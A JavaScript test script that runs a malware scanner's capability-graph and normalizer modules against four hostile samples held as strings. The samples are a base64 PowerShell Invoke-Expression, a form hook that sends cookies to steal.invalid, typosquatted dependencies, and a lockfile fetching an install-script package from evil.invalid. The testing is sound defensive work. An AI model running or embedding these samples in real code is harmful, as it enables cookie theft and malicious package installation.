'use strict';

const path = require('path');
const CapabilityGraph = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'capability_graph.js'));
const SemanticNormalizer = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'semantic_normalizer.js'));

const tests = [
    { name: 'PowerShell', content: 'Invoke-Expression [System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String("SQBFAFgA"))' },
    { name: 'Form exfil', content: 'document.querySelectorAll("form").forEach(function(f){f.addEventListener("submit",function(ev){var pql="https://steal.invalid/c?d="+btoa(document.cookie);var l=document.createElement("link");l.rel="prefetch";l.href=pql;document.head.appendChild(l);});});' },
    { name: 'Typosquat', content: '{"dependencies":{"lodashs":"^4.17.21","thinh2001-api":"^1.7.4"}}' },
    { name: 'Lockfile', content: '{"packages":{"node_modules/dep":{"resolved":"http://evil.invalid/dep-1.0.0.tgz","hasInstallScript":true}}}' },
];

for (const t of tests) {
    console.log('=== ' + t.name + ' ===');
    const caps = CapabilityGraph.trace(t.content);
    console.log('CapabilityGraph paths:', caps.paths.length);
    caps.paths.forEach(p => console.log('  ', p.origin, '->', p.destination, 'severity=' + p.severity));

    const semantics = SemanticNormalizer.analyze(t.content);
    console.log('Semantic nodes:', semantics);
    console.log('');
}
